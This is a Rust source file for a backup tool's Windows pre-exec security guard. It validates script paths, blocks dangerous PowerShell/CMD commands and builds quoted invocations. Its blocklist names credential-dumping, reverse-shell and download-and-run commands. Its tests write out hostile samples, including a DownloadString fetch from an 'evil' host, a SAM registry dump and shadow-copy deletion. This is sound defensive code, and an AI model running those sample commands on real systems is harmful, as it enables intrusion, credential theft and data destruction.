//! Static security guard and safe invocation builder for Windows PowerShell / CMD
//! remote backup scripts (`pre_exec`) and interactive Ops commands.

use crate::common::windows_path::{
    build_powershell_invocation, is_canonical_windows_path_within_roots, normalize_windows_path,
    parent_windows_path, powershell_single_quote, to_windows_native_path,
};
use crate::config::{PreExecConfig, PreExecMode, SecurityConfig};
use crate::error::{MavltBackupError, Result};

const MAX_INLINE_SCRIPT_BYTES: usize = 16 * 1024;
const MAX_SCRIPT_PATH_LEN: usize = 260;
const MAX_ARG_LEN: usize = 128;
const MAX_ARGS_COUNT: usize = 16;

pub const WIN_RM_WILDCARD_BLOCK_MSG: &str =
    "安全策略已拦截高危命令：禁止使用通配符或相对路径执行批量删除 (`Remove-Item *` / `del *` / `Remove-Item .`)";

pub fn resolved_windows_subdir_script_name(pre: &PreExecConfig) -> &str {
    pre.script_name
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or("backup.ps1")
}

/// Validates a Windows directory or script path against strict character allowlist and `allowed_prefixes`.
/// Returns the canonical Win32-OpenSSH SFTP path (`/D:/Scripts/backup.ps1`).
pub fn validate_windows_script_path(
    raw_path: &str,
    allowed_prefixes: &[String],
    require_script_ext: bool,
) -> Result<String> {
    let trimmed = raw_path.trim();
    if trimmed.is_empty() || trimmed.len() > MAX_SCRIPT_PATH_LEN {
        return Err(MavltBackupError::Validation(
            "Windows pre_exec.script_path 必须为非空绝对路径（<= 260 字符，例如 D:/Scripts/backup.ps1）"
                .into(),
        ));
    }
    let canon = normalize_windows_path(trimmed)?;
    if canon == "." || canon == "/" {
        return Err(MavltBackupError::Security(
            "Windows pre_exec.script_path 必须为具体盘符绝对路径（例如 D:/Scripts/backup.ps1）"
                .into(),
        ));
    }
    let native = to_windows_native_path(&canon)?;
    // Strict allowlist: ASCII alnum, path chars, single spaces (quoted safely in PowerShell).
    // Blocks quotes, `$`, backticks, semicolons, pipes, redirections, parens, and ampersands.
    if !native
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '\\' | '/' | ':' | '.' | '_' | '-' | ' '))
    {
        return Err(MavltBackupError::Security(
            "Windows pre_exec.script_path 包含不允许的特殊字符（仅允许字母数字、空格与 /\\:._-）"
                .into(),
        ));
    }
    if require_script_ext {
        let lower = canon.to_ascii_lowercase();
        if !(lower.ends_with(".ps1") || lower.ends_with(".bat") || lower.ends_with(".cmd")) {
            return Err(MavltBackupError::Security(
                "Windows pre_exec 脚本必须以 .ps1、.bat 或 .cmd 结尾".into(),
            ));
        }
    }
    if !allowed_prefixes.is_empty() {
        let win_prefixes: Vec<String> = allowed_prefixes
            .iter()
            .filter_map(|p| normalize_windows_path(p).ok())
            .filter(|p| p != ".")
            .collect();
        if !is_canonical_windows_path_within_roots(&canon, &win_prefixes) {
            return Err(MavltBackupError::Security(format!(
                "Windows pre_exec 路径 '{native}' 不在 security.allowed_script_prefixes 允许范围内"
            )));
        }
    }
    Ok(canon)
}

fn validate_windows_script_name_pattern(name: &str) -> Result<()> {
    if name.is_empty() || name.len() > 128 {
        return Err(MavltBackupError::Validation(
            "pre_exec.script_name 长度必须在 1..=128 字符之间（例如 backup.ps1 或 *.ps1）".into(),
        ));
    }
    if name.contains('/') || name.contains('\\') || name.contains("..") || name.contains(':') {
        return Err(MavltBackupError::Security(
            "pre_exec.script_name 不能包含路径分隔符、冒号或 '..'".into(),
        ));
    }
    if !name
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '*'))
    {
        return Err(MavltBackupError::Security(format!(
            "pre_exec.script_name '{name}' 包含非法字符（仅允许 [a-zA-Z0-9._*-]）"
        )));
    }
    Ok(())
}

fn validate_windows_subdir_name(name: &str) -> Result<()> {
    let trimmed = name.trim();
    if trimmed.is_empty() || trimmed.len() > 128 {
        return Err(MavltBackupError::Validation(
            "pre_exec 子目录过滤项长度必须在 1..=128 字符之间".into(),
        ));
    }
    if trimmed.contains('/')
        || trimmed.contains('\\')
        || trimmed.contains(':')
        || trimmed == "."
        || trimmed == ".."
    {
        return Err(MavltBackupError::Security(format!(
            "非法的 pre_exec 子目录名 '{trimmed}'"
        )));
    }
    if !trimmed
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | ' '))
    {
        return Err(MavltBackupError::Security(format!(
            "pre_exec 子目录名 '{trimmed}' 包含不允许的字符"
        )));
    }
    Ok(())
}

fn validate_windows_script_arg(arg: &str) -> Result<()> {
    if arg.is_empty() || arg.len() > MAX_ARG_LEN {
        return Err(MavltBackupError::Validation(
            "每个 pre_exec.args 参数长度必须在 1..=128 字符之间".into(),
        ));
    }
    if !arg.chars().all(|c| {
        c.is_ascii_alphanumeric() || matches!(c, '/' | '\\' | '.' | '_' | '-' | ':' | '=' | ',')
    }) {
        return Err(MavltBackupError::Security(format!(
            "pre_exec 参数 '{arg}' 包含不允许的 Shell 元字符"
        )));
    }
    Ok(())
}

pub fn validate_windows_pre_exec(
    pre: &PreExecConfig,
    fallback_base_path: Option<&str>,
    sec: &SecurityConfig,
) -> Result<()> {
    if !pre.enabled {
        return Ok(());
    }
    if !sec.allow_remote_exec {
        return Err(MavltBackupError::Security(
            "remote pre_exec is globally disabled by security.allow_remote_exec = false".into(),
        ));
    }
    if pre.timeout_secs < 5 || pre.timeout_secs > 3600 {
        return Err(MavltBackupError::Validation(
            "pre_exec.timeout_secs must be between 5 and 3600 seconds".into(),
        ));
    }
    if pre.wait_after_secs > 60 {
        return Err(MavltBackupError::Validation(
            "pre_exec.wait_after_secs must be <= 60 seconds".into(),
        ));
    }

    match pre.mode {
        PreExecMode::ScriptPath => {
            let path = pre.script_path.as_deref().map(str::trim).unwrap_or("");
            validate_windows_script_path(path, &sec.allowed_script_prefixes, true)?;
            if pre.args.len() > MAX_ARGS_COUNT {
                return Err(MavltBackupError::Validation(format!(
                    "pre_exec.args cannot exceed {MAX_ARGS_COUNT} arguments"
                )));
            }
            for arg in &pre.args {
                validate_windows_script_arg(arg)?;
            }
        }
        PreExecMode::PerSubdirScript => {
            let base = pre
                .subdir_base_path
                .as_deref()
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .or_else(|| fallback_base_path.map(str::trim).filter(|s| !s.is_empty()))
                .unwrap_or("");
            validate_windows_script_path(base, &sec.allowed_script_prefixes, false)?;
            let script_name = resolved_windows_subdir_script_name(pre);
            validate_windows_script_name_pattern(script_name)?;
            if pre.args.len() > MAX_ARGS_COUNT {
                return Err(MavltBackupError::Validation(format!(
                    "pre_exec.args cannot exceed {MAX_ARGS_COUNT} arguments"
                )));
            }
            for arg in &pre.args {
                validate_windows_script_arg(arg)?;
            }
            for dir in pre.include_subdirs.iter().chain(pre.exclude_subdirs.iter()) {
                validate_windows_subdir_name(dir)?;
            }
        }
        PreExecMode::InlineScript => {
            if !sec.allow_inline_scripts {
                return Err(MavltBackupError::Security(
                    "inline dynamic scripts are disabled by security.allow_inline_scripts = false (use script_path allowlist mode)".into(),
                ));
            }
            let script = pre.inline_script.as_deref().unwrap_or("");
            if script.trim().is_empty() {
                return Err(MavltBackupError::Validation(
                    "pre_exec.inline_script cannot be empty when mode = inline_script".into(),
                ));
            }
            if script.len() > MAX_INLINE_SCRIPT_BYTES {
                return Err(MavltBackupError::Validation(format!(
                    "pre_exec.inline_script exceeds max size ({MAX_INLINE_SCRIPT_BYTES} bytes)"
                )));
            }
            if script.bytes().any(|b| b == 0) {
                return Err(MavltBackupError::Security(
                    "pre_exec.inline_script cannot contain NUL bytes".into(),
                ));
            }
            audit_dangerous_windows_script_with_options(script, sec.block_rm_wildcard_or_relative)?;
        }
    }
    Ok(())
}

/// Joins PowerShell backtick (`) and CMD caret (^) line continuations so obfuscated multi-line
/// commands are audited as single logical statements.
fn join_windows_continuations(script: &str) -> Vec<String> {
    let mut lines = Vec::new();
    let mut acc = String::new();
    let mut in_block_comment = false;

    for raw in script.lines() {
        let mut trimmed = raw.trim();
        if in_block_comment {
            if let Some((_, rest)) = trimmed.split_once("#>") {
                in_block_comment = false;
                trimmed = rest.trim();
            } else {
                continue;
            }
        }
        if let Some((before, after)) = trimmed.split_once("<#") {
            if let Some((_, tail)) = after.split_once("#>") {
                let merged = format!("{} {}", before.trim(), tail.trim());
                if !merged.trim().is_empty() {
                    acc.push_str(merged.trim());
                    let compact = acc
                        .split_whitespace()
                        .collect::<Vec<_>>()
                        .join(" ")
                        .to_ascii_lowercase();
                    if !compact.is_empty() {
                        lines.push(compact);
                    }
                    acc.clear();
                }
                continue;
            } else {
                in_block_comment = true;
                trimmed = before.trim();
            }
        }
        if acc.is_empty() && (trimmed.is_empty() || trimmed.starts_with('#')) {
            continue;
        }
        if let Some(prefix) = trimmed
            .strip_suffix('`')
            .or_else(|| trimmed.strip_suffix('^'))
        {
            acc.push_str(prefix);
            acc.push(' ');
        } else {
            acc.push_str(trimmed);
            let compact: String = acc
                .split_whitespace()
                .collect::<Vec<_>>()
                .join(" ")
                .to_ascii_lowercase();
            if !compact.is_empty() {
                lines.push(compact);
            }
            acc.clear();
        }
    }
    if !acc.trim().is_empty() {
        let compact: String = acc
            .split_whitespace()
            .collect::<Vec<_>>()
            .join(" ")
            .to_ascii_lowercase();
        if !compact.is_empty() {
            lines.push(compact);
        }
    }
    lines
}

fn split_windows_segments(line: &str) -> Vec<&str> {
    line.split([';', '|', '&', '(', ')', '{', '}'])
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .collect()
}

fn normalize_win_cmd(raw: &str) -> &str {
    let trimmed = raw.trim_matches(['"', '\'', '`']);
    let after_slash = trimmed.rsplit(['\\', '/']).next().unwrap_or(trimmed);
    after_slash.strip_suffix(".exe").unwrap_or(after_slash)
}

fn extract_effective_win_command<'a>(tokens: &'a [&'a str]) -> Option<(&'a str, &'a [&'a str])> {
    let mut i = 0;
    while i < tokens.len() {
        let base = normalize_win_cmd(tokens[i]);
        match base {
            "&" | "." | "if" | "else" | "try" | "catch" | "finally" | "do" => {
                i += 1;
            }
            _ => {
                return Some((base, &tokens[i + 1..]));
            }
        }
    }
    None
}

fn is_windows_critical_target(raw: &str) -> bool {
    let cleaned = raw
        .trim_matches(['"', '\'', '`'])
        .replace('/', "\\")
        .to_ascii_lowercase();
    if cleaned.is_empty() {
        return false;
    }
    if matches!(
        cleaned.as_str(),
        "\\" | "\\*"
            | "~"
            | "~\\"
            | "~\\*"
            | "$env:systemroot"
            | "$env:windir"
            | "$env:systemdrive"
            | "$env:userprofile"
            | "$env:programfiles"
            | "%systemroot%"
            | "%windir%"
            | "%systemdrive%"
            | "%userprofile%"
    ) {
        return true;
    }
    let bytes = cleaned.as_bytes();
    if bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' {
        let rest = cleaned[2..].trim_end_matches('*').trim_end_matches('\\');
        return matches!(
            rest,
            "" | "\\windows"
                | "\\windows\\system32"
                | "\\windows\\syswow64"
                | "\\program files"
                | "\\program files (x86)"
                | "\\programdata"
                | "\\programdata\\ssh"
                | "\\users"
                | "\\boot"
                | "\\recovery"
                | "\\system volume information"
        );
    }
    false
}

fn is_windows_wildcard_or_relative_target(raw: &str) -> bool {
    let cleaned = raw.trim_matches(['"', '\'', '`']);
    if cleaned.is_empty() {
        return false;
    }
    if matches!(
        cleaned,
        "." | ".\\" | "./" | ".." | "..\\" | "../" | "*" | ".*" | ".\\*" | "./*" | "..\\*"
    ) {
        return true;
    }
    if cleaned.contains('*') || cleaned.contains('?') {
        return true;
    }
    if cleaned.starts_with('$') || cleaned.starts_with('%') {
        return true;
    }
    false
}

fn has_windows_file_redirect(compact_line: &str) -> bool {
    let bytes = compact_line.as_bytes();
    let mut idx = 0;
    let mut in_single = false;
    let mut in_double = false;
    while idx < bytes.len() {
        let b = bytes[idx];
        if b == b'\'' && !in_double {
            in_single = !in_single;
            idx += 1;
            continue;
        }
        if b == b'"' && !in_single {
            in_double = !in_double;
            idx += 1;
            continue;
        }
        if !in_single && !in_double && b == b'>' {
            let mut j = idx + 1;
            if j < bytes.len() && bytes[j] == b'>' {
                j += 1;
            }
            if j < bytes.len() && bytes[j] == b'&' {
                idx = j + 1;
                continue;
            }
            while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                j += 1;
            }
            let target = compact_line[j..]
                .split_whitespace()
                .next()
                .unwrap_or("")
                .trim_matches(['"', '\'', ';', ')']);
            if !target.is_empty() && !matches!(target, "$null" | "nul") {
                return true;
            }
        }
        idx += 1;
    }
    false
}

/// Static security audit for Windows PowerShell/CMD backup scripts.
pub fn audit_dangerous_windows_script_with_options(
    script: &str,
    block_rm_wildcard_or_relative: bool,
) -> Result<()> {
    let normalized_lines = join_windows_continuations(script);
    let joined = normalized_lines.join("\n");

    const BLOCKED_SUBSTRINGS: &[(&str, &str)] = &[
        ("format-volume", "禁止执行磁盘格式化 (`Format-Volume`)"),
        ("clear-disk", "禁止清空物理磁盘 (`Clear-Disk`)"),
        ("remove-partition", "禁止删除磁盘分区 (`Remove-Partition`)"),
        ("initialize-disk", "禁止重新初始化磁盘 (`Initialize-Disk`)"),
        ("diskpart", "禁止调用磁盘分区工具 (`diskpart`)"),
        ("cipher /w", "禁止擦除磁盘空闲扇区 (`cipher /w`)"),
        (
            "vssadmin delete shadows",
            "禁止删除系统卷影副本 (`vssadmin delete shadows`)",
        ),
        (
            "wbadmin delete",
            "禁止删除 Windows 系统备份 (`wbadmin delete`)",
        ),
        ("stop-computer", "禁止关闭 Windows 主机 (`Stop-Computer`)"),
        (
            "restart-computer",
            "禁止重启 Windows 主机 (`Restart-Computer`)",
        ),
        ("shutdown /s", "禁止关闭主机 (`shutdown /s`)"),
        ("shutdown /r", "禁止重启主机 (`shutdown /r`)"),
        ("shutdown /p", "禁止关闭主机 (`shutdown /p`)"),
        ("shutdown -s", "禁止关闭主机 (`shutdown -s`)"),
        ("shutdown -r", "禁止重启主机 (`shutdown -r`)"),
        (
            "set-netfirewallprofile",
            "禁止修改或关闭 Windows 防火墙 (`Set-NetFirewallProfile`)",
        ),
        (
            "netsh advfirewall set",
            "禁止修改或关闭 Windows 防火墙 (`netsh advfirewall set`)",
        ),
        (
            "set-mppreference",
            "禁止修改或关闭 Windows Defender (`Set-MpPreference`)",
        ),
        (
            "stop-service sshd",
            "禁止停止 SSH 服务导致失联 (`Stop-Service sshd`)",
        ),
        (
            "stop-service 'sshd'",
            "禁止停止 SSH 服务导致失联 (`Stop-Service sshd`)",
        ),
        (
            "stop-service \"sshd\"",
            "禁止停止 SSH 服务导致失联 (`Stop-Service sshd`)",
        ),
        ("set-service sshd", "禁止禁用 SSH 服务 (`Set-Service sshd`)"),
        ("sc stop sshd", "禁止停止 SSH 服务 (`sc stop sshd`)"),
        ("sc.exe stop sshd", "禁止停止 SSH 服务 (`sc.exe stop sshd`)"),
        ("sc delete", "禁止删除系统服务 (`sc delete`)"),
        ("sc.exe delete", "禁止删除系统服务 (`sc.exe delete`)"),
        (
            "administrators_authorized_keys",
            "禁止篡改 OpenSSH 管理员授权公钥 (`administrators_authorized_keys`)",
        ),
        (
            "authorized_keys",
            "禁止篡改 SSH 授权公钥 (`authorized_keys`)",
        ),
        (
            "reg save hklm",
            "禁止导出系统注册表凭据配置单元 (`reg save HKLM`)",
        ),
        ("reg export hklm\\sam", "禁止导出 SAM 凭据 (`reg export`)"),
        ("ntdsutil", "禁止调用 AD 凭据导出工具 (`ntdsutil`)"),
        ("mimikatz", "禁止执行凭据提取工具 (`mimikatz`)"),
        ("sekurlsa", "禁止执行凭据提取命令 (`sekurlsa`)"),
        ("new-localuser", "禁止创建系统账号 (`New-LocalUser`)"),
        ("remove-localuser", "禁止删除系统账号 (`Remove-LocalUser`)"),
        (
            "add-localgroupmember",
            "禁止修改本地管理员组 (`Add-LocalGroupMember`)",
        ),
        ("set-localuser", "禁止修改本地账号口令 (`Set-LocalUser`)"),
        ("net user", "禁止修改 Windows 账号与口令 (`net user`)"),
        (
            "net localgroup",
            "禁止修改 Windows 用户组 (`net localgroup`)",
        ),
        (
            "invoke-expression",
            "禁止使用 `Invoke-Expression` 动态绕过审计",
        ),
        ("-encodedcommand", "禁止使用 `-EncodedCommand` 绕过命令审计"),
        ("-enc ", "禁止使用 `-enc` 编码参数绕过命令审计"),
        (
            "frombase64string",
            "禁止使用 Base64 解码动态执行 (`FromBase64String`)",
        ),
        (
            "downloadstring",
            "禁止远端下载并执行脚本 (`DownloadString`)",
        ),
        (
            "net.sockets.tcpclient",
            "禁止 PowerShell 反弹 Shell (`TCPClient`)",
        ),
        (
            "set-executionpolicy unrestricted",
            "禁止全局放宽执行策略 (`Set-ExecutionPolicy Unrestricted`)",
        ),
        ("drop database", "禁止直接删除数据库 (`DROP DATABASE`)"),
        ("drop schema", "禁止直接删除数据库 Schema (`DROP SCHEMA`)"),
        ("truncate table", "禁止直接清空数据表 (`TRUNCATE TABLE`)"),
        ("flushall", "禁止清空全部 Redis 数据 (`FLUSHALL`)"),
        ("flushdb", "禁止清空 Redis 当前库 (`FLUSHDB`)"),
    ];

    for (needle, reason) in BLOCKED_SUBSTRINGS {
        if joined.contains(needle) {
            return Err(MavltBackupError::Security(format!(
                "安全策略已拦截 Windows 高危命令：{reason}"
            )));
        }
    }

    for line in &normalized_lines {
        for segment in split_windows_segments(line) {
            let tokens: Vec<&str> = segment.split_whitespace().collect();
            if tokens.is_empty() {
                continue;
            }
            let Some((cmd, args)) = extract_effective_win_command(&tokens) else {
                continue;
            };

            if cmd == "iex" {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截 Windows 高危命令：禁止使用 `iex` 动态执行".into(),
                ));
            }
            if cmd == "format"
                && args.iter().any(|a| {
                    a.len() >= 2 && a.as_bytes()[0].is_ascii_alphabetic() && a.as_bytes()[1] == b':'
                })
            {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截 Windows 高危命令：禁止格式化磁盘 (`format`)".into(),
                ));
            }
            if cmd == "robocopy"
                && args
                    .iter()
                    .any(|a| matches!(*a, "/mir" | "/purge" | "-mir" | "-purge"))
            {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截 Windows 高危命令：禁止执行带 `/MIR` 或 `/PURGE` 的 `robocopy` 清空目录".into(),
                ));
            }
            if matches!(
                cmd,
                "remove-item" | "ri" | "rm" | "del" | "erase" | "rd" | "rmdir"
            ) {
                let mut targets = Vec::new();
                let mut recursive_or_force = false;
                let mut i = 0;
                while i < args.len() {
                    let a = args[i];
                    if matches!(
                        a,
                        "-recurse" | "-r" | "-force" | "-fo" | "/s" | "/q" | "/f" | "-rf" | "-fr"
                    ) {
                        recursive_or_force = true;
                        i += 1;
                        continue;
                    }
                    if matches!(a, "-path" | "-literalpath") {
                        if let Some(next) = args.get(i + 1) {
                            targets.push(*next);
                            i += 2;
                            continue;
                        }
                    }
                    if !a.starts_with('-') && !a.starts_with('/') {
                        targets.push(a);
                    }
                    i += 1;
                }
                if targets.iter().any(|t| is_windows_critical_target(t)) {
                    return Err(MavltBackupError::Security(
                        "安全策略已拦截 Windows 高危命令：禁止删除盘符根目录或关键系统目录".into(),
                    ));
                }
                if block_rm_wildcard_or_relative
                    && targets
                        .iter()
                        .any(|t| is_windows_wildcard_or_relative_target(t))
                {
                    return Err(MavltBackupError::Security(WIN_RM_WILDCARD_BLOCK_MSG.into()));
                }
                if block_rm_wildcard_or_relative && recursive_or_force && targets.len() > 1 {
                    return Err(MavltBackupError::Security(
                        "安全策略已拦截 Windows 高危命令：禁止单条删除命令同时递归删除多个目标"
                            .into(),
                    ));
                }
            }
        }
    }
    Ok(())
}

/// Stricter interactive guard for Windows Server Ops custom diagnostic commands:
/// blocks ALL file deletions, truncation/clobber redirects, and nested interpreter invocations.
pub fn audit_dangerous_windows_ops_command_with_options(
    cmd_line: &str,
    block_rm_wildcard_or_relative: bool,
) -> Result<()> {
    audit_dangerous_windows_script_with_options(cmd_line, block_rm_wildcard_or_relative)?;

    for compact in join_windows_continuations(cmd_line) {
        if has_windows_file_redirect(&compact) {
            return Err(MavltBackupError::Security(
                "安全策略已拦截：运维命令框禁止使用重定向覆写或清空服务器文件（修改配置请使用「配置文件」安全编辑器）".into(),
            ));
        }

        for segment in split_windows_segments(&compact) {
            let tokens: Vec<&str> = segment.split_whitespace().collect();
            if tokens.is_empty() {
                continue;
            }
            let Some((cmd, args)) = extract_effective_win_command(&tokens) else {
                continue;
            };
            if matches!(
                cmd,
                "out-file" | "set-content" | "add-content" | "clear-content" | "clc" | "ac"
            ) {
                return Err(MavltBackupError::Security(format!(
                    "安全策略已拦截：运维命令框禁止写入或清空文件 (`{cmd}`)"
                )));
            }
            if matches!(
                cmd,
                "remove-item" | "ri" | "rm" | "del" | "erase" | "rd" | "rmdir"
            ) {
                let mut path_targets: Vec<&str> = Vec::new();
                let mut i = 0;
                while i < args.len() {
                    let a = args[i];
                    if matches!(a, "-path" | "-literalpath") {
                        if let Some(next) = args.get(i + 1) {
                            path_targets.push(*next);
                            i += 2;
                            continue;
                        }
                    } else if !a.starts_with('-') && !a.starts_with('/') {
                        path_targets.push(a);
                    }
                    i += 1;
                }
                let allowed_override = !block_rm_wildcard_or_relative
                    && !path_targets.is_empty()
                    && path_targets
                        .iter()
                        .all(|t| is_windows_wildcard_or_relative_target(t));
                if !allowed_override {
                    return Err(MavltBackupError::Security(format!(
                        "安全策略已拦截：运维命令框禁止执行删除类命令 (`{cmd}`)。如需删除文件请前往「文件管理」开启删除锁并经二次验证后操作"
                    )));
                }
            }
            if matches!(
                cmd,
                "powershell" | "pwsh" | "cmd" | "wscript" | "cscript" | "mshta"
            ) && args.iter().any(|a| {
                matches!(
                    *a,
                    "-c" | "-command" | "/c" | "/k" | "-e" | "-enc" | "-encodedcommand"
                )
            }) {
                return Err(MavltBackupError::Security(format!(
                    "安全策略已拦截：运维命令框禁止嵌套启动内联解释器 (`{cmd}`)"
                )));
            }
        }
    }
    Ok(())
}

fn build_windows_script_ps_body(
    native_script_path: &str,
    native_work_dir: Option<&str>,
    args: &[String],
) -> String {
    let mut ps = String::new();
    if let Some(dir) = native_work_dir {
        ps.push_str(&format!(
            "Set-Location -LiteralPath {};\n",
            powershell_single_quote(dir)
        ));
    }
    let lower = native_script_path.to_ascii_lowercase();
    let q_script = powershell_single_quote(native_script_path);
    if lower.ends_with(".bat") || lower.ends_with(".cmd") {
        ps.push_str("& cmd.exe /d /c ");
        ps.push_str(&q_script);
        for a in args {
            ps.push(' ');
            ps.push_str(&powershell_single_quote(a));
        }
        ps.push_str(";\nexit $LASTEXITCODE\n");
    } else {
        ps.push_str("& ");
        ps.push_str(&q_script);
        for a in args {
            ps.push(' ');
            ps.push_str(&powershell_single_quote(a));
        }
        ps.push_str(";\nif ($null -ne $LASTEXITCODE -and $LASTEXITCODE -ne 0) { exit $LASTEXITCODE } elseif (-not $?) { exit 1 }\n");
    }
    ps
}

/// Builds a shell-injection-proof Windows PowerShell invocation for `pre_exec`.
pub fn build_safe_windows_exec_invocation(
    pre: &PreExecConfig,
    sec: &SecurityConfig,
) -> Result<(String, Option<Vec<u8>>)> {
    validate_windows_pre_exec(pre, None, sec)?;
    match pre.mode {
        PreExecMode::ScriptPath => {
            let raw = pre
                .script_path
                .as_deref()
                .ok_or_else(|| MavltBackupError::Validation("missing pre_exec.script_path".into()))?
                .trim();
            let canon = validate_windows_script_path(raw, &sec.allowed_script_prefixes, true)?;
            let native_script = to_windows_native_path(&canon)?;
            let native_dir = if pre.run_in_script_dir {
                parent_windows_path(&canon).and_then(|p| to_windows_native_path(&p).ok())
            } else {
                None
            };
            let body =
                build_windows_script_ps_body(&native_script, native_dir.as_deref(), &pre.args);
            Ok(build_powershell_invocation(&body))
        }
        PreExecMode::PerSubdirScript => Err(MavltBackupError::Validation(
            "per_subdir_script mode must use build_safe_windows_subdir_exec_invocation".into(),
        )),
        PreExecMode::InlineScript => {
            let script = pre.inline_script.as_deref().ok_or_else(|| {
                MavltBackupError::Validation("missing pre_exec.inline_script".into())
            })?;
            let wrapped = format!("$ErrorActionPreference = 'Stop';\n{script}\n");
            Ok(build_powershell_invocation(&wrapped))
        }
    }
}

/// Builds a safe PowerShell invocation for a single discovered Windows multi-tenant script.
pub fn build_safe_windows_subdir_exec_invocation(
    subdir_path: &str,
    script_path: &str,
    args: &[String],
    run_in_script_dir: bool,
    sec: &SecurityConfig,
) -> Result<(String, Option<Vec<u8>>)> {
    if !sec.allow_remote_exec {
        return Err(MavltBackupError::Security(
            "remote pre_exec is globally disabled by security.allow_remote_exec = false".into(),
        ));
    }
    let canon_dir = validate_windows_script_path(subdir_path, &sec.allowed_script_prefixes, false)?;
    let canon_script =
        validate_windows_script_path(script_path, &sec.allowed_script_prefixes, true)?;
    if args.len() > MAX_ARGS_COUNT {
        return Err(MavltBackupError::Validation(format!(
            "pre_exec.args cannot exceed {MAX_ARGS_COUNT} arguments"
        )));
    }
    for arg in args {
        validate_windows_script_arg(arg)?;
    }
    let native_dir = to_windows_native_path(&canon_dir)?;
    let native_script = to_windows_native_path(&canon_script)?;
    let body = build_windows_script_ps_body(
        &native_script,
        if run_in_script_dir {
            Some(native_dir.as_str())
        } else {
            None
        },
        args,
    );
    Ok(build_powershell_invocation(&body))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_windows_exec_guard_blocks_dangerous_powershell_and_cmd() {
        for bad in [
            "Format-Volume -DriveLetter D",
            "Clear-Disk -Number 1 -RemoveData",
            "Remove-Item -Recurse -Force C:\\",
            "rm -rf C:\\Windows",
            "del /f /s /q D:\\Backups\\*",
            "Remove-Item .\\* -Recurse",
            "Stop-Service sshd",
            "Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False",
            "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil/a.ps1')",
            "iex $payload",
            "powershell -EncodedCommand SQBFAFgA",
            "reg save HKLM\\SAM C:\\temp\\sam.hiv",
            "vssadmin delete shadows /all /quiet",
            "robocopy C:\\empty D:\\prod /MIR",
            "net user hacker P@ss123 /add",
            "Restart-Computer -Force",
        ] {
            assert!(
                audit_dangerous_windows_script_with_options(bad, true).is_err(),
                "must block dangerous Windows script: {bad}"
            );
        }

        // Safe Windows SQL Server / IIS backup script should pass
        let safe = r#"
$stamp = Get-Date -Format 'yyyyMMdd-HHmmss'
sqlcmd -S localhost -Q "BACKUP DATABASE [ERP] TO DISK = N'D:\SQLBackups\erp_$stamp.bak' WITH COMPRESSION"
Get-FileHash "D:\SQLBackups\erp_$stamp.bak" -Algorithm SHA256
"#;
        assert!(audit_dangerous_windows_script_with_options(safe, true).is_ok());

        // Interactive ops guard blocks redirection and Out-File / Set-Content
        assert!(audit_dangerous_windows_ops_command_with_options(
            "Get-Process | Out-File C:\\temp\\a.txt",
            true
        )
        .is_err());
        assert!(audit_dangerous_windows_ops_command_with_options(
            "echo hacked > C:\\Windows\\System32\\drivers\\etc\\hosts",
            true
        )
        .is_err());
        assert!(audit_dangerous_windows_ops_command_with_options(
            "Get-Process | Sort-Object CPU -Descending | Select-Object -First 10",
            true
        )
        .is_ok());
    }

    #[test]
    fn test_windows_script_path_and_invocation() {
        let sec = SecurityConfig {
            allow_remote_exec: true,
            allowed_script_prefixes: vec!["D:\\Scripts".into()],
            ..Default::default()
        };
        assert!(validate_windows_script_path(
            "d:/scripts/dump_sql.ps1",
            &sec.allowed_script_prefixes,
            true
        )
        .is_ok());
        assert!(validate_windows_script_path(
            "D:\\Scripts_evil\\dump.ps1",
            &sec.allowed_script_prefixes,
            true
        )
        .is_err());
        assert!(validate_windows_script_path(
            "D:\\Scripts\\dump.exe",
            &sec.allowed_script_prefixes,
            true
        )
        .is_err());

        let (cmd, stdin) = build_safe_windows_subdir_exec_invocation(
            "/D:/Scripts/tenant-a",
            "/D:/Scripts/tenant-a/backup.ps1",
            &["--full".into()],
            true,
            &sec,
        )
        .unwrap();
        assert!(cmd.contains("powershell.exe"));
        assert!(cmd.contains("-EncodedCommand "));
        assert!(stdin.is_none());
    }
}
